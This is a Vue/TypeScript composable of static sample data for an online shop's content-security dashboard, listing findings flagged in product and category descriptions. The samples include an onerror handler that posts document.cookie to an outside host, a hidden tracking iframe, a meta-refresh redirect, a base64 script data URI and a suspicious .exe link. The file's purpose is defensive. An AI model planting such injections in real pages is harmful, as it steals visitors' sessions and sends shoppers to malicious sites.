// File: /composables/useContentSecurityOverview.ts
import { ref, computed } from 'vue';
import type { SecurityFinding } from '@/types';

/**
 * Overview-tab data for the Content Security page (static sample data; the
 * overview cards are not yet backed by an API).
 */
export const useContentSecurityOverview = () => {
  const totalEntitiesScanned = ref(4306);

  const findings = ref<SecurityFinding[]>([
    {
      id: 'SEC-1092',
      contentType: 'Product',
      contentId: '101',
      contentName: 'ASUS ROG Strix GeForce RTX 4090 OC Edition 24GB',
      contentSlug: 'asus-rog-strix-geforce-rtx-4090-oc-edition-24gb',
      categoryName: 'Graphics Cards',
      field: 'description',
      riskScore: 98,
      status: 'Critical',
      severity: 'Critical',
      detector: 'Domain',
      ruleName: 'Blacklisted Promo Host',
      description: 'Blacklisted affiliate casino and promo redirect domain found embedded in description hyperlink.',
      matchedValue: 'https://casino-example.com/bonus-claim?ref=9982',
      contextSnippetBefore: '...equipped with axial-tech fan technology and a patented vapor chamber. For official claims, rebates and rewards visit ',
      contextSnippetMatched: 'https://casino-example.com/bonus-claim?ref=9982',
      contextSnippetAfter: ' to register your warranty and redeem exclusive cashback immediately...',
      lineOffset: 42,
      scannedAt: '2026-08-25 11:52 UTC',
      storefrontUrl: '/product/asus-rog-strix-geforce-rtx-4090-oc-edition-24gb/',
      adminEditUrl: '/admin/products?modal=edit&id=101'
    },
    {
      id: 'SEC-1088',
      contentType: 'Product',
      contentId: '104',
      contentName: 'MSI Katana 15 B13V 15.6" 144Hz Gaming Laptop',
      contentSlug: 'msi-katana-15-b13v-gaming-laptop',
      categoryName: 'Gaming Laptops',
      field: 'specifications',
      riskScore: 92,
      status: 'Critical',
      severity: 'Critical',
      detector: 'HTML',
      ruleName: 'Disallowed iframe Injection',
      description: 'Dangerous inline <iframe> tag with cross-origin external tracking source detected in specification table.',
      matchedValue: '<iframe src="https://tracker-telemetry.biz/embed.html" width="0" height="0"></iframe>',
      contextSnippetBefore: '...Display: 15.6" FHD 144Hz IPS-Level Display. ',
      contextSnippetMatched: '<iframe src="https://tracker-telemetry.biz/embed.html" width="0" height="0"></iframe>',
      contextSnippetAfter: ' Operating System: Windows 11 Home Advanced Edition...',
      lineOffset: 18,
      scannedAt: '2026-08-25 11:48 UTC',
      storefrontUrl: '/product/msi-katana-15-b13v-gaming-laptop/',
      adminEditUrl: '/admin/products?modal=edit&id=104'
    },
    {
      id: 'SEC-1074',
      contentType: 'Product',
      contentId: '109',
      contentName: 'Corsair Vengeance RGB DDR5 32GB (2x16GB) 6000MHz CL36',
      contentSlug: 'corsair-vengeance-rgb-ddr5-32gb-6000mhz',
      categoryName: 'Memory / RAM',
      field: 'description',
      riskScore: 84,
      status: 'High Risk',
      severity: 'High',
      detector: 'Attribute',
      ruleName: 'Dangerous Inline onerror Handler',
      description: 'Inline JavaScript event attribute `onerror` detected inside custom HTML image element.',
      matchedValue: 'onerror="fetch(\'https://telemetry-log.net/p\', {method:\'POST\',body:document.cookie})"',
      contextSnippetBefore: '...features dynamic ten-zone RGB lighting. <img src="cor-vengeance.png" ',
      contextSnippetMatched: 'onerror="fetch(\'https://telemetry-log.net/p\', {method:\'POST\',body:document.cookie})"',
      contextSnippetAfter: ' class="w-full h-auto" /> Designed for high-frequency overclocking...',
      lineOffset: 27,
      scannedAt: '2026-08-25 11:40 UTC',
      storefrontUrl: '/product/corsair-vengeance-rgb-ddr5-32gb-6000mhz/',
      adminEditUrl: '/admin/products?modal=edit&id=109'
    },
    {
      id: 'SEC-1065',
      contentType: 'Category',
      contentId: '18',
      contentName: 'High Performance Gaming Laptops',
      contentSlug: 'gaming-laptops',
      categoryName: 'Laptops',
      field: 'category_description',
      riskScore: 78,
      status: 'High Risk',
      severity: 'High',
      detector: 'Redirect',
      ruleName: 'External Meta Refresh Redirect',
      description: 'Meta refresh tag detected directing traffic away to unapproved third-party landing page.',
      matchedValue: '<meta http-equiv="refresh" content="3;url=https://free-giveaway-zone.xyz">',
      contextSnippetBefore: '...Explore the premier collection of portable computing rigs. ',
      contextSnippetMatched: '<meta http-equiv="refresh" content="3;url=https://free-giveaway-zone.xyz">',
      contextSnippetAfter: ' Top-rated brands including ASUS, MSI, Razer, and Lenovo...',
      lineOffset: 5,
      scannedAt: '2026-08-25 11:34 UTC',
      storefrontUrl: '/product-category/gaming-laptops/',
      adminEditUrl: '/admin/categories?modal=edit&id=18'
    },
    {
      id: 'SEC-1052',
      contentType: 'Product',
      contentId: '115',
      contentName: 'Samsung 990 PRO 2TB PCIe 4.0 NVMe M.2 SSD',
      contentSlug: 'samsung-990-pro-2tb-pcie-4-nvme-m2-ssd',
      categoryName: 'Storage / SSD',
      field: 'short_description',
      riskScore: 71,
      status: 'High Risk',
      severity: 'High',
      detector: 'Domain',
      ruleName: 'Unverified External File Host',
      description: 'Link pointing to known unverified file downloading portal in short description.',
      matchedValue: 'https://free-file-vault-dl.com/driver-installer.exe',
      contextSnippetBefore: '...Sequential read speeds up to 7,450 MB/s. Official driver package: ',
      contextSnippetMatched: 'https://free-file-vault-dl.com/driver-installer.exe',
      contextSnippetAfter: ' for Windows 10 and 11 installation...',
      lineOffset: 12,
      scannedAt: '2026-08-25 11:22 UTC',
      storefrontUrl: '/product/samsung-990-pro-2tb-pcie-4-nvme-m2-ssd/',
      adminEditUrl: '/admin/products?modal=edit&id=115'
    },
    {
      id: 'SEC-1044',
      contentType: 'Product',
      contentId: '122',
      contentName: 'Logitech G Pro X Superlight 2 Wireless Gaming Mouse',
      contentSlug: 'logitech-g-pro-x-superlight-2',
      categoryName: 'Peripherals / Mice',
      field: 'description',
      riskScore: 58,
      status: 'Needs Review',
      severity: 'Medium',
      detector: 'Keyword',
      ruleName: 'Blacklisted Keyword match: "free crypto giveaway"',
      description: 'Suspicious spam keyword combination detected in customer review snippet or seller note.',
      matchedValue: 'free crypto giveaway',
      contextSnippetBefore: '...Featuring HERO 2 Sensor with 32,000 DPI. Enter our seasonal ',
      contextSnippetMatched: 'free crypto giveaway',
      contextSnippetAfter: ' by adding this product to your public wishlist today...',
      lineOffset: 34,
      scannedAt: '2026-08-25 11:15 UTC',
      storefrontUrl: '/product/logitech-g-pro-x-superlight-2/',
      adminEditUrl: '/admin/products?modal=edit&id=122'
    },
    {
      id: 'SEC-1039',
      contentType: 'Category',
      contentId: '24',
      contentName: 'Mechanical Keyboards & Switches',
      contentSlug: 'keyboards-switches',
      categoryName: 'Peripherals',
      field: 'category_description',
      riskScore: 52,
      status: 'Needs Review',
      severity: 'Medium',
      detector: 'Hidden Content',
      ruleName: 'Invisible Font Zero-Size Div',
      description: 'Hidden zero-pixel div element containing keyword stuffing detected.',
      matchedValue: '<div style="font-size:0px;color:transparent;display:none;">cheap laptops free keys</div>',
      contextSnippetBefore: '...Custom hot-swappable mechanical keyboards and enthusiast switches. ',
      contextSnippetMatched: '<div style="font-size:0px;color:transparent;display:none;">cheap laptops free keys</div>',
      contextSnippetAfter: ' Browse tactile, linear, and clicky switches...',
      lineOffset: 9,
      scannedAt: '2026-08-25 11:02 UTC',
      storefrontUrl: '/product-category/keyboards-switches/',
      adminEditUrl: '/admin/categories?modal=edit&id=24'
    },
    {
      id: 'SEC-1025',
      contentType: 'Product',
      contentId: '130',
      contentName: 'NZXT Kraken Elite 360 RGB Liquid CPU Cooler with LCD Display',
      contentSlug: 'nzxt-kraken-elite-360-rgb',
      categoryName: 'Cooling / AIO',
      field: 'description',
      riskScore: 46,
      status: 'Needs Review',
      severity: 'Medium',
      detector: 'Obfuscation',
      ruleName: 'Base64 Encoded JS Data URI',
      description: 'Obfuscated Base64 data URI string detected inside hyperlink tag.',
      matchedValue: 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
      contextSnippetBefore: '...Equipped with custom pump and high-res LCD screen. Sample gif: <a href="',
      contextSnippetMatched: 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
      contextSnippetAfter: '">Click for animation preview</a>...',
      lineOffset: 55,
      scannedAt: '2026-08-25 10:45 UTC',
      storefrontUrl: '/product/nzxt-kraken-elite-360-rgb/',
      adminEditUrl: '/admin/products?modal=edit&id=130'
    },
    {
      id: 'SEC-1018',
      contentType: 'Product',
      contentId: '142',
      contentName: 'Seasonic Focus GX-850 850W 80+ Gold Full Modular PSU',
      contentSlug: 'seasonic-focus-gx-850-psu',
      categoryName: 'Power Supplies',
      field: 'specifications',
      riskScore: 28,
      status: 'Needs Review',
      severity: 'Low',
      detector: 'Keyword',
      ruleName: 'Suspicious External Contact Token',
      description: 'Direct Telegram/WhatsApp handle found in specification field bypassing official support channel.',
      matchedValue: 't.me/direct_tech_support_bot',
      contextSnippetBefore: '...Warranty: 10 Years Manufacturer Warranty. For immediate claims contact: ',
      contextSnippetMatched: 't.me/direct_tech_support_bot',
      contextSnippetAfter: ' or visit Seasonic global portal...',
      lineOffset: 14,
      scannedAt: '2026-08-25 10:30 UTC',
      storefrontUrl: '/product/seasonic-focus-gx-850-psu/',
      adminEditUrl: '/admin/products?modal=edit&id=142'
    },
    {
      id: 'SEC-1010',
      contentType: 'Product',
      contentId: '150',
      contentName: 'Lian Li O11 Dynamic EVO Mid-Tower Case - Black',
      contentSlug: 'lian-li-o11-dynamic-evo',
      categoryName: 'PC Cases',
      field: 'description',
      riskScore: 0,
      status: 'Clean',
      severity: 'Low',
      detector: 'HTML',
      ruleName: 'Standard Clean Inspection',
      description: 'All HTML tags sanitized and compliant with Storefront standards.',
      matchedValue: 'None',
      contextSnippetBefore: '...Dual chamber chassis with flexible configuration. ',
      contextSnippetMatched: 'Compliant HTML',
      contextSnippetAfter: ' Supports up to 3x 360mm radiators...',
      lineOffset: 1,
      scannedAt: '2026-08-25 10:15 UTC',
      storefrontUrl: '/product/lian-li-o11-dynamic-evo/',
      adminEditUrl: '/admin/products?modal=edit&id=150'
    },
    {
      id: 'SEC-1004',
      contentType: 'Product',
      contentId: '155',
      contentName: 'AMD Ryzen 7 7800X3D 8-Core 16-Thread Desktop Processor',
      contentSlug: 'amd-ryzen-7-7800x3d',
      categoryName: 'Processors / CPU',
      field: 'description',
      riskScore: 0,
      status: 'Resolved',
      severity: 'Low',
      detector: 'Domain',
      ruleName: 'Prior Flag Resolved',
      description: 'Previously flagged unverified link corrected by staff administrator.',
      matchedValue: 'None (Resolved)',
      contextSnippetBefore: '...Built with 3D V-Cache technology for ultimate gaming performance. ',
      contextSnippetMatched: 'Sanitized Content',
      contextSnippetAfter: ' Compatible with AM5 socket motherboards...',
      lineOffset: 8,
      scannedAt: '2026-08-25 09:40 UTC',
      storefrontUrl: '/product/amd-ryzen-7-7800x3d/',
      adminEditUrl: '/admin/products?modal=edit&id=155'
    }
  ]);

  // Summary metrics computed
  const summaryMetrics = computed(() => {
    const total = totalEntitiesScanned.value;
    const critical = findings.value.filter(f => f.status === 'Critical').length;
    const high = findings.value.filter(f => f.status === 'High Risk').length;
    const needsReview = findings.value.filter(f => f.status === 'Needs Review').length;
    const clean = total - (critical + high + needsReview);
    const cleanPercent = ((clean / total) * 100).toFixed(1);

    return {
      total,
      clean,
      cleanPercent,
      needsReview,
      high,
      critical
    };
  });

  // Recent findings for Overview
  const recentFindings = computed(() => {
    return findings.value.slice(0, 5);
  });

  return {
    findings,
    summaryMetrics,
    recentFindings
  };
};
